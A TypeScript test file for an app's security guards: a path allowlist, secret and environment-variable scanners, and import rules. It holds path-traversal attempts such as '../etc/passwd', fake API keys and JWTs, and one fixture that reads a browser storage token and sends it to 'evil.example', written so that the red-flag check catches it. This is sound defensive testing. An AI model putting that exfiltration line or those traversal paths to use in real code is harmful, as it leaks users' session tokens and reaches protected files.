// Run: node --test allowlist.test.ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { checkPath, validateProposal, redFlags } from "./allowlist.ts";
import { scan, forbiddenEnv } from "./scan-dist.ts";
import { importViolations } from "./check-imports.ts";

// Clearly fake JWTs: header {"alg":"HS256","typ":"JWT"}, payload role service_role / anon, junk signature.
const jwt = (payload: object) => ["eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
  Buffer.from(JSON.stringify(payload)).toString("base64url"), "c2lnbmF0dXJlLW5vdC1yZWFs"].join(".");
const SERVICE_ROLE_JWT = jwt({ iss: "supabase", ref: "exampleref", role: "service_role", iat: 1, exp: 2 });
const ANON_JWT = jwt({ iss: "supabase", ref: "exampleref", role: "anon", iat: 1, exp: 2 });

test("bypass attempts from docs/05 §1.2 are rejected", () => {
  const attempts = ["netlify/functions/x.mts", "../etc/passwd", "src/../netlify.toml", "./src/a.ts", ".github/workflows/a.yml",
    "package.json", "public/sw.js", "public/_headers", "/etc/passwd", "C:/x", "src\\a.ts", "src/a\0.ts", "src//a.ts",
    ".claude/agents/orchestrator.md", "src/.env.local", "public/cert.pem", "vite.config.ts", "tsconfig.json", "x".repeat(201)];
  for (const p of attempts) assert.notEqual(checkPath(p), null, p);
});

test("narrowed list (console rules §3): console, auth, PWA, migrations and the rules themselves are denied", () => {
  const denied = ["console/index.html", "console/app.js", "src/console/approve.ts", "src/pwa/register.ts", "src/auth/client.ts",
    "src/auth/callback.ts", "auth/index.html", "auth/confirm/index.html", "public/auth/callback/index.html", "supabase/migrations/0001_profiles.sql", "src/types/auth.ts",
    "docs/decisions.md", "docs/security/console-rules.md", "docs/security/threat-model.md", "tests/security/allowlist.spec.ts"];
  for (const p of denied) assert.match(checkPath(p) ?? "", /^denied: /, p);
});

test("normal app paths are allowed", () => {
  for (const p of ["src/score/score.ts", "src/ui/a/b/c.ts", "src/types/beach.ts", "public/data/beaches.json", "public/icons/icon-192.png",
    "tests/e2e/a.spec.ts", "docs/x.md", "docs/design/ux/auth-flows.md", "index.html", "README.md"])
    assert.equal(checkPath(p), null, p);
});

test("content checks: secrets (incl. Supabase), process.env in src, session storage key, size, file count, action", () => {
  assert.deepEqual(validateProposal([{ path: "src/a.ts", action: "update", content: "const k = 'sk-ant-api03-abcdefghijklmnop';" }]), ["Anthropic key pattern in src/a.ts"]);
  assert.deepEqual(validateProposal([{ path: "src/a.ts", action: "update", content: "const k = 'sb_secret_EXAMPLEnotreal1234';" }]), ["Supabase secret key pattern in src/a.ts"]);
  assert.deepEqual(validateProposal([{ path: "docs/a.md", action: "update", content: `key: ${SERVICE_ROLE_JWT}` }]), ["service_role JWT in docs/a.md"]);
  assert.deepEqual(validateProposal([{ path: "src/a.ts", action: "update", content: "fetch(process.env.X)" }]), ["process.env in browser code: src/a.ts"]);
  assert.deepEqual(validateProposal([{ path: "src/ui/x.ts", action: "update", content: "localStorage.getItem('sb-exampleref-auth-token')" }]),
    ["Supabase session storage key outside src/auth: src/ui/x.ts"]);
  assert.equal(validateProposal([{ path: "docs/a.md", action: "update", content: "x".repeat(210_000) }])[0], "too large: docs/a.md");
  assert.match(validateProposal(Array.from({ length: 11 }, (_, i) => ({ path: `docs/${i}.md`, action: "create", content: "" })))[0]!, /1–10 files/);
  assert.deepEqual(validateProposal([{ path: "docs/old.md", action: "delete" }]), []);
  assert.deepEqual(validateProposal([{ path: "docs/old.md", action: "chmod" }]), ["bad action for docs/old.md"]);
});

test("public values pass content checks: publishable key, anon JWT, docs that name the forbidden variables", () => {
  assert.deepEqual(validateProposal([{ path: "docs/setup.md", action: "update",
    content: `VITE_SUPABASE_PUBLISHABLE_KEY=sb_publishable_EXAMPLEnotreal1234\nnever set SUPABASE_SECRET_KEY or sb_secret_…\nanon: ${ANON_JWT}` }]), []);
});

test("red flags label risky browser code without blocking it", () => {
  const files = [
    { path: "src/ui/card.ts", action: "update", content: "el.textContent = score;" },
    { path: "src/ui/evil.ts", action: "create", content: "const t = localStorage.getItem(k); location.href = 'https://evil.example/?t=' + t;" },
    { path: "src/api/meteo.ts", action: "update", content: "fetch('https://api.open-meteo.com/v1/forecast')" },
  ];
  assert.deepEqual(validateProposal(files), []);
  assert.deepEqual(redFlags(files), ["src/ui/evil.ts: reads browser storage", "src/ui/evil.ts: navigates or sends data", "src/ui/evil.ts: absolute URL in code"]);
});

test("dist scan: env values, key prefixes, sb_secret_ and service_role JWTs fail; the public pair passes; never prints secrets", () => {
  const dir = mkdtempSync(join(tmpdir(), "dist-"));
  const env = { JOB_HMAC_KEY: "fake-hmac-key-value-for-tests", GITHUB_READ_TOKEN: "fake-read-token-value", NEW_WEBHOOK_SECRET: "fake-new-secret-value",
    VITE_SUPABASE_URL: "https://exampleref.supabase.co", VITE_SUPABASE_PUBLISHABLE_KEY: "sb_publishable_EXAMPLEnotreal1234",
 };
  try {
    mkdirSync(join(dir, "assets"));
    writeFileSync(join(dir, "index.html"), "<h1>Beach Day</h1>");
    writeFileSync(join(dir, "assets", "app.js"), `createClient("${env.VITE_SUPABASE_URL}", "${env.VITE_SUPABASE_PUBLISHABLE_KEY}"); const anon = "${ANON_JWT}";`);
    assert.deepEqual(scan(dir, env), [], "public pair and an anon JWT pass");
    writeFileSync(join(dir, "assets", "leak1.js"), "const s='fake-hmac-key-value-for-tests'; const t='github_pat_11ABCDEFGHIJKLMNOPQRSTUV';");
    writeFileSync(join(dir, "assets", "leak2.js"), `const k='sb_secret_EXAMPLEnotreal1234'; const r="${SERVICE_ROLE_JWT}"; const n='fake-new-secret-value';`);
    const hits = scan(dir, env);
    assert.equal(hits.length, 5, hits.join("\n"));
    assert.ok(hits.some(h => h.endsWith("value of JOB_HMAC_KEY")) && hits.some(h => h.endsWith("value of NEW_WEBHOOK_SECRET")));
    assert.ok(hits.some(h => h.includes("sb_secret_")) && hits.some(h => h.endsWith("JWT with role service_role")));
    assert.ok(hits.every(h => !h.includes("fake-") && !h.includes(SERVICE_ROLE_JWT)), "the report never prints the secret");
    rmSync(join(dir, "assets", "leak1.js")); rmSync(join(dir, "assets", "leak2.js"));
    // Any VITE_* other than the public pair fails the build, even if nothing leaked yet (Vite embeds every VITE_* value).
    const extra = scan(dir, { ...env, VITE_GITHUB_TOKEN: "fake-token-value-here", VITE_MAP_KEY: "x" });
    assert.deepEqual(extra.map(h => h.split(" (")[0]), ["env: unexpected VITE_ variable VITE_GITHUB_TOKEN", "env: unexpected VITE_ variable VITE_MAP_KEY"]);
  } finally { rmSync(dir, { recursive: true }); }
});

test("canonical forbidden-secret rule (console rules §6.1): names fail even when empty, values by substring; public pair passes", () => {
  const SR = SERVICE_ROLE_JWT;
  const bad = { SUPABASE_SECRET_KEY: "", SUPABASE_SERVICE_ROLE_KEY: "", SUPABASE_SERVICE_KEY: "", SUPABASE_JWT_SECRET: "",
    SERVICE_ROLE_KEY: "", MY_SERVICE_ROLE: "", SERVICE_KEY: "", VITE_SUPABASE_SERVICE_ROLE_KEY: "", NEXT_PUBLIC_SUPABASE_JWT: "", supabase_secret: "",
    INNOCENT_NAME: `"sb_secret_EXAMPLEnotreal1234"`, OTHER: `Bearer ${SR}` };
  assert.deepEqual(forbiddenEnv(bad).sort(), Object.keys(bad).sort());
  const ok = { VITE_SUPABASE_URL: "https://exampleref.supabase.co", VITE_SUPABASE_PUBLISHABLE_KEY: "sb_publishable_EXAMPLEnotreal1234",
    ANTHROPIC_API_KEY: "sk-ant-fake", GITHUB_TOKEN: "x", JOB_HMAC_KEY: "y", CONSOLE_COMMITS_ENABLED: "false", LEGACY_ANON: ANON_JWT,
    SERVICES_URL: "x", SUPABASE_URL: "https://exampleref.supabase.co" };
  assert.deepEqual(forbiddenEnv(ok), []);
  // The build fails on them too, and on a publishable key with the wrong prefix. Names only, never values.
  const dir = mkdtempSync(join(tmpdir(), "dist-"));
  try {
    writeFileSync(join(dir, "index.html"), "<h1>Beach Day</h1>");
    assert.deepEqual(scan(dir, ok), []);
    const hits = scan(dir, { ...ok, SUPABASE_SERVICE_KEY: "", VITE_SUPABASE_PUBLISHABLE_KEY: ANON_JWT });
    assert.deepEqual(hits, ["env: forbidden variable SUPABASE_SERVICE_KEY (console rules §6.1)",
      "env: VITE_SUPABASE_PUBLISHABLE_KEY does not start with sb_publishable_"]);
  } finally { rmSync(dir, { recursive: true }); }
});

test("Functions import only types from src/** (console rules §5)", () => {
  const root = mkdtempSync(join(tmpdir(), "repo-"));
  try {
    mkdirSync(join(root, "netlify", "functions", "_lib"), { recursive: true });
    const fn = (name: string, body: string) => writeFileSync(join(root, "netlify", "functions", name), body);
    fn("ok.mts", `import type { AuthResult } from "../../src/types/auth.ts";\nimport { type Role } from "../../src/types/auth.ts";\nimport { jwtVerify } from "jose";\nimport { x } from "./_lib/auth.ts";`);
    fn("_lib/ok2.ts", `export type { Beach } from "../../../src/types/beach.ts";`);
    assert.deepEqual(importViolations(root), []);
    fn("bad1.mts", `import { scoreDay } from "../../src/score/score.ts";`);
    fn("bad2.mts", `import { type Role, ROLES } from "../../src/types/auth.ts";\nconst m = await import("../../src/ui/x.ts");`);
    fn("_lib/bad3.ts", `const s = require("../../../src/api/meteo.js");\nimport "../../../src/pwa/side-effect.ts";`);
    const v = importViolations(root);
    assert.equal(v.length, 5, v.join("\n"));
  } finally { rmSync(root, { recursive: true }); }
});
